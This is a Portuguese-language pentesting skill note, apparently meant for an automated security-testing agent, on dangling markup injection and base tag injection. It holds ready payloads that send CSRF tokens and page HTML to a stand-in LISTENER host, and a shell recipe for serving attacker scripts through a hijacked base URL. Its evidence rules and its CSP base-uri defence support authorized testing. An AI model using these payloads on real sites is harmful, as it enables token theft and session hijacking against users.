---
title: XSS — Dangling markup e injeção na tag base
tags: [xss, dangling-markup, base, exfiltracao, csp, sem-javascript, csrf]
upstream: xss-skills-material/Dangling Markup Injection.md, xss-skills-material/Injeção HTML na tag base.md
---

# XSS — dangling markup e injeção na tag `<base>`

> Duas técnicas de impacto **sem executar JavaScript**: capturar o HTML que vem
> depois da injeção (dangling markup) e reescrever a base dos caminhos relativos
> (`<base>`). Funcionam onde `script-src 'none'` bloquearia um XSS clássico.

## Quando usar

- HTML injection confirmada, mas scripts bloqueados (CSP forte ou filtro).
- Você quer provar impacto (vazamento de token/dado) sem JS.
- A página carrega scripts/recursos com caminho relativo.

---

## Parte A — Dangling markup

### 1. Ideia

Você abre uma tag que busca recurso externo e **deixa o atributo sem fechar**. O
navegador "come" todo o HTML seguinte até a próxima aspa, enviando esse trecho
para o seu servidor.

### 2. Cenário

```html
<input type="text" name="input" value="USER_INPUT">
<input type="hidden" name="csrf_token" value="s3cr3t_t0k3n_123">
```

Payload:

```html
"><img src='https://LISTENER/log?data=
```

Resultado no DOM:

```html
<input ... value=""><img src='https://LISTENER/log?data=
<input type="hidden" name="csrf_token" value='s3cr3t_t0k3n_123'>
```

O navegador trata tudo até a próxima `'` como parte da URL. Seu servidor recebe:

```
GET /log?data=%0A%3Cinput...name%3D%22csrf_token%22%20value%3D s3cr3t_t0k3n_123
```

### 3. Tags que servem

Qualquer atributo que carregue recurso externo:

```html
<img src='https://LISTENER/log?d=
<video><source src='https://LISTENER/log?d=
<link rel='stylesheet' href='https://LISTENER/log?d=
<meta http-equiv="refresh" content='0; url=https://LISTENER/log?d=
```

### 4. Quando CSP bloqueia recurso externo

Se `img-src 'self'` (ou similar) impede o `<img>`, troque por tags que
**aguardam interação** ou que reescrevem a base:

```html
"><a href='https://LISTENER/log?data=
```

Um `<a>` gigante sobre a tela captura o clique e envia os dados pendentes.

```html
"><base href="https://LISTENER/">
```

(ver Parte B)

### 5. Limitações

- Precisa de uma aspa **depois** do ponto de injeção para delimitar o vazamento.
- `<img>` é automático; `<a>` exige clique.
- CSP com `img-src 'self'` bloqueia a requisição, mas o dado **pode** ainda
  vazar por `base-uri` ausente ou por uma tag permitida.

---

## Parte B — Injeção na tag `<base>`

### 1. Ideia

`<base href="https://LISTENER/">` redefine a origem de **todos** os caminhos
relativos. Se a página usa `<script src="js/app.js">`, o navegador passa a
buscar `https://LISTENER/js/app.js` — seu código.

### 2. Condições

1. HTML injection (idealmente no `<head>`, mas muitos navegadores aceitam no
   `<body>`).
2. A página carrega scripts/recursos com caminho **relativo**.
3. CSP sem `base-uri 'self'`/`'none'`.

### 3. Payload

```html
<base href="https://LISTENER/">
```

Teste rápido: injete `<base href="//exemplo-invalido.test/">` e veja se o layout
quebra (recursos passam a 404 do domínio de teste).

### 4. Servidor do atacante

Espelhe o caminho do script relativo:

```bash
mkdir -p js
echo "alert(93471)" > js/app.js
python3 -m http.server 80
```

Se o script real for `/assets/jquery.js`, crie `assets/jquery.js` no seu
servidor.

### 5. Por que o CSP não impede

Um CSP como `script-src 'self' https://trusted.com` **não** protege contra
`<base>`: o navegador continua achando que carrega de `'self'`, mas o `self` foi
redefinido. O único impedimento real é:

```http
Content-Security-Policy: base-uri 'none';
```

ou `base-uri 'self';`.

### 6. Impacto

Equivalente a XSS crítico (controle de scripts da página), desde que o atacante
consiga servir o caminho relativo. Pode levar a roubo de sessão, keylogging e
ações em nome do usuário.

---

## Evidência mínima (`record_finding`)

- `evidence` (dangling): linha de log do listener com o conteúdo capturado
  (redija o segredo; mostre só o suficiente para provar).
- `evidence` (base): HTML renderizado com `<base>` + prova de que um recurso
  relativo passou a ser buscado no seu servidor (log de acesso).
- `control_evidence`: a mesma página sem injeção, mostrando o caminho relativo
  original.
- `impact`: qual dado vazou / qual script passou a ser controlado.

## Cobertura (`record_coverage`)

- `html-injection` — injeção confirmada?
- `dangling-markup` — tag aberta capturou conteúdo?
- `base-uri-csp` — diretiva presente?
- `base-injection` — `<base>` aceito e recursos relativos desviados?

## Falsos positivos e kill signals

- CSP com `base-uri 'self'`/`'none'` → base injection não funciona.
- Todos os scripts usam caminho absoluto (`https://...`) → base não afeta.
- Dangling markup sem aspa delimitadora depois do ponto de injeção → nada vaza.
- `<img src=...>` bloqueado por CSP e sem alternativa → sem vazamento.
- Conteúdo capturado é apenas HTML público (sem segredo) → impacto baixo.

## Orçamento e parada

- São técnicas de **impacto**, não de descoberta: use depois de confirmar HTML
  injection.
- Uma prova de vazamento/desvio basta; não repita em todas as páginas.
- Se `base-uri` está configurado e `img-src 'self'`, registre a limitação e
  volte para `xss-exfiltracao-e-impacto`.
